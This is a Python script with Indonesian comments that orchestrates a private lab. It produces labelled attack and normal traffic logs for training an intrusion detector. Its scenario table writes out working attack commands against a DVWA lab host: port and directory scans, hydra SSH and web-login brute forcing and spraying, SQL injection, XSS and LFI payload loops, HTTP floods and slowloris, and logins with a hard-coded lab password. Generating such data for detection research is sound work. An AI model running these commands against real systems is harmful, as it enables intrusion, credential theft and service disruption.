"""Jalankan satu sesi lab dari laptop: user normal + beberapa skenario serangan,
catat label ke data/sessions/labels.csv, lalu simpan log sesi ke data/sessions/sNN/.

  python3 lab/orchestrate.py setup            # kirim lab ke VPS + pasang
  python3 lab/orchestrate.py run 1 2 3 ...    # jalankan sesi
  python3 lab/orchestrate.py teardown
Sesi 1-4 = latih, 5 = validasi, 6-8 = uji (uji juga memuat varian yang tidak ada di latih).
"""
import csv
import random
import shlex
import subprocess
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
OUT = ROOT / "data" / "sessions"
T, W = "172.30.0.1", "http://172.30.0.1"
SSHO = "-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 -o PreferredAuthentications=password"
SPLIT = {1: "train", 2: "train", 3: "train", 4: "train", 5: "val", 6: "test", 7: "test", 8: "test"}

# id: (kelas, jumlah IP, batas detik, hanya-uji, perintah)
S = {
    "R_portscan":  ("R", 1, 120, False, f"nmap -sT -Pn -T4 -p1-2000 {T}"),
    "R_nikto":     ("R", 1, 130, False, f"nikto -h {W}/ -maxtime 110s -nointeractive"),
    "R_dirscan":   ("R", 1, 120, False, f"gobuster dir -q --no-error -t 10 -u {W}/dvwa/ -w /usr/share/dirb/wordlists/common.txt"),
    "R_slowscan":  ("R", 1, 300, True, f"for p in $(shuf -n 30 /usr/share/dirb/wordlists/common.txt); do curl -s -o /dev/null {W}/$p; sleep 8; done"),
    "BF_ssh":      ("BF", 1, 150, False, f"hydra -l root -P passwords.txt -t 4 -I ssh://{T}"),
    "BF_spray":    ("BF", 1, 120, False, f"hydra -L users.txt -p 'Summer2024!' -t 4 -I ssh://{T}"),
    "BF_web":      ("BF", 1, 120, False, f"hydra -l admin -P passwords.txt -t 4 -I {T} http-post-form '/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed'"),
    "BF_dist":     ("BF", 5, 120, False, f"shuf -n 25 passwords.txt > /tmp/p; hydra -l root -P /tmp/p -t 2 -I ssh://{T}"),
    "BF_slow":     ("BF", 1, 300, True, f"for i in $(seq 8); do sshpass -p x$RANDOM ssh {SSHO} root@{T} true; sleep 35; done"),
    "C_bruteforce": ("C", 1, 240, False, f"hydra -l labuser -P passwords.txt -t 4 -I -f ssh://{T}; "
                     f"sshpass -p waskita123 ssh {SSHO} labuser@{T} 'sudo -n /usr/bin/id; sudo -n /usr/bin/cat /etc/hostname; uname -a'"),
    "C_leaked":    ("C", 1, 120, True, f"for i in 1 2; do sshpass -p waskita123 ssh {SSHO} labuser@{T} 'sudo -n /usr/bin/id; sudo -n /usr/bin/uptime'; sleep 30; done"),
    "W_sqlmap":    ("W", 1, 150, False, f"C=$(sh dvwa_cookie.sh); sqlmap --batch --level=1 --risk=1 --technique=BEU --threads=2 "
                     f"-u '{W}/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit' --cookie=\"$C; security=low\""),
    "W_sqli":      ("W", 1, 120, False, f"C=$(sh dvwa_cookie.sh); for p in \"1' or '1'='1\" \"1' union select user,password from users#\" \"1' and sleep(2)#\" \"1 union select 1,2--\"; do "
                     f"curl -s -o /dev/null -A 'Mozilla/5.0' -b \"$C; security=low\" --get --data-urlencode \"id=$p\" -d Submit=Submit {W}/dvwa/vulnerabilities/sqli/; sleep 3; done"),
    "W_xss":       ("W", 1, 120, False, f"C=$(sh dvwa_cookie.sh); for r in 1 2; do while read -r p; do curl -s -o /dev/null -A 'Mozilla/5.0' -b \"$C; security=low\" "
                     f"--get --data-urlencode \"name=$p\" {W}/dvwa/vulnerabilities/xss_r/; sleep 2; done < xss.txt; done"),
    "W_lfi":       ("W", 1, 120, False, f"C=$(sh dvwa_cookie.sh); for r in 1 2; do while read -r p; do curl -s -o /dev/null -A 'Mozilla/5.0' -b \"$C; security=low\" "
                     f"\"{W}/dvwa/vulnerabilities/fi/?page=$p\"; sleep 2; done < lfi.txt; done"),
    "D_flood":     ("D", 1, 90, False, f"ab -q -n 30000 -c 60 -s 5 {W}/"),
    "D_ddos":      ("D", 6, 90, False, f"ab -q -n 6000 -c 20 -s 5 {W}/"),
    "D_slowloris": ("D", 1, 160, False, f"python3 slowloris.py {T} 300 150"),
    # aktivitas sah yang mirip serangan (untuk menguji false positive)
    "N_typo":      ("N", 1, 60, False, f"for p in salah1 salah2 salah3 waskita123; do sshpass -p $p ssh {SSHO} labuser@{T} uptime; sleep 4; done"),
    "N_spike":     ("N", 8, 150, False, "python3 usersim.py --minutes 2 --burst"),
    "N_admin":     ("N", 1, 120, False, f"for i in 1 2 3; do sshpass -p waskita123 ssh {SSHO} labuser@{T} 'sudo -n /usr/bin/uptime; sudo -n /usr/bin/id'; sleep 30; done"),
    "N_404":       ("N", 1, 60, False, f"for p in old.html lama/ promo.php img/logo2.png kontak.html; do curl -s -o /dev/null -A 'Mozilla/5.0' {W}/$p; sleep 5; done"),
}


def vps(cmd, **kw):
    return subprocess.run(["ssh", "-o", "BatchMode=yes", "mc", cmd], text=True, capture_output=True, **kw)


def vps_time():
    return float(vps("date +%s.%N").stdout)


# Latih: semua 14 skenario non-uji. Validasi & uji: tiap sesi memuat kelas R, BF, C, W, D + 1 normal-mirip.
# Varian *_slow* dan C_leaked hanya ada di sesi uji (belum pernah dilihat saat latih).
PLAN = {
    1: ["BF_ssh", "R_portscan", "W_sqlmap", "D_flood", "N_404"],
    2: ["R_nikto", "BF_spray", "C_bruteforce", "W_xss", "N_typo"],
    3: ["BF_dist", "D_ddos", "W_lfi", "R_dirscan", "N_spike"],
    4: ["BF_web", "W_sqli", "D_slowloris", "C_bruteforce", "N_admin"],
    5: ["R_nikto", "BF_ssh", "W_sqli", "D_flood", "C_bruteforce", "N_typo"],
    6: ["R_slowscan", "BF_spray", "W_xss", "D_slowloris", "C_bruteforce", "N_admin"],
    7: ["R_portscan", "BF_slow", "W_sqlmap", "D_ddos", "C_bruteforce", "N_spike"],
    8: ["R_dirscan", "BF_dist", "W_lfi", "D_flood", "C_leaked", "N_404"],
}
assert set(n for p in PLAN.values() for n in p) == set(S)
assert not any(S[n][3] for s in (1, 2, 3, 4) for n in PLAN[s])  # varian uji tidak bocor ke latih


def plan(sess):
    pick = list(PLAN[sess])
    random.Random(sess).shuffle(pick)
    return pick


def run(sess):
    OUT.mkdir(parents=True, exist_ok=True)
    labels = OUT / "labels.csv"
    new = not labels.exists()
    names = plan(sess)
    est = sum(S[n][2] for n in names) + 100 * len(names) + 120
    ipn = iter(range(1, 199))
    rows = []
    print(f"sesi {sess} ({SPLIT[sess]}): {names}, ±{est // 60} menit", flush=True)

    # user normal latar belakang sepanjang sesi
    t0 = vps_time()
    bg = [f"172.30.{sess}.{200 + i}" for i in range(5)]
    for i, ip in enumerate(bg):
        vps(f"docker run -d --rm --name lab-s{sess}-bg{i} --network labnet --ip {ip} waskita-lab "
            f"python3 usersim.py --minutes {est / 60:.1f}")
    time.sleep(60)

    for name in names:
        cls, n, limit, _, cmd = S[name]
        ips = [f"172.30.{sess}.{next(ipn)}" for _ in range(n)]
        runs = " & ".join(f"docker run --rm --name lab-s{sess}-{name}-{k} --network labnet --ip {ip} waskita-lab "
                          f"timeout {limit} bash -c {shlex.quote(cmd)} >/dev/null 2>&1" for k, ip in enumerate(ips))
        start = vps_time()
        vps(f"{runs} & wait", timeout=limit + 120)
        end = vps_time()
        rows.append([sess, SPLIT[sess], name, cls, ";".join(ips), f"{start:.0f}", f"{end:.0f}"])
        print(f"  {name:13s} {cls:2s} {end - start:5.0f} dtk  {ips[0]}{'…' if n > 1 else ''}", flush=True)
        time.sleep(random.Random(name).uniform(60, 120))

    vps(f"docker rm -f {' '.join(f'lab-s{sess}-bg{i}' for i in range(5))}")
    t1 = vps_time()
    rows.append([sess, SPLIT[sess], "normal_bg", "N", ";".join(bg), f"{t0:.0f}", f"{t1:.0f}"])
    with open(labels, "a", newline="") as f:
        w = csv.writer(f)
        if new:
            w.writerow(["session", "split", "scenario", "cls", "ips", "start", "end"])
        w.writerows(rows)
    save_logs(sess, t0 - 30, t1 + 30)


def save_logs(sess, t0, t1):
    """Ambil log VPS (termasuk yang sudah dirotasi) dan simpan baris dalam jendela sesi."""
    sys.path.insert(0, str(ROOT))
    from waskita.parse import parse
    d = OUT / f"s{sess:02d}"
    d.mkdir(exist_ok=True)
    for name, files in (("auth.log", "/var/log/auth.log.1 /var/log/auth.log"),
                        ("access.log", "/var/log/nginx/access.log.1 /var/log/nginx/access.log")):
        raw = vps(f"cat {files} 2>/dev/null").stdout.splitlines(keepends=True)
        keep = [ln for ln in raw if (e := parse(ln)) and t0 <= e["ts"] <= t1]
        (d / name).write_text("".join(keep))
        print(f"  simpan {d.name}/{name}: {len(keep)} baris", flush=True)


def main():
    cmd = sys.argv[1] if len(sys.argv) > 1 else ""
    if cmd == "setup":
        tar = subprocess.run(["tar", "-C", str(ROOT / "lab"), "-cf", "-", "."], capture_output=True, check=True).stdout
        subprocess.run(["ssh", "mc", "rm -rf /opt/waskita-lab && mkdir -p /opt/waskita-lab && tar -xf - -C /opt/waskita-lab "
                        "&& bash /opt/waskita-lab/setup_vps.sh"], input=tar, check=True)
    elif cmd == "teardown":
        subprocess.run(["ssh", "mc", "bash /opt/waskita-lab/teardown_vps.sh"], check=True)
    elif cmd == "run":
        for s in sys.argv[2:]:
            run(int(s))
    elif cmd == "plan":
        for s in SPLIT:
            print(s, SPLIT[s], plan(s))
    else:
        print(__doc__)


if __name__ == "__main__":
    main()
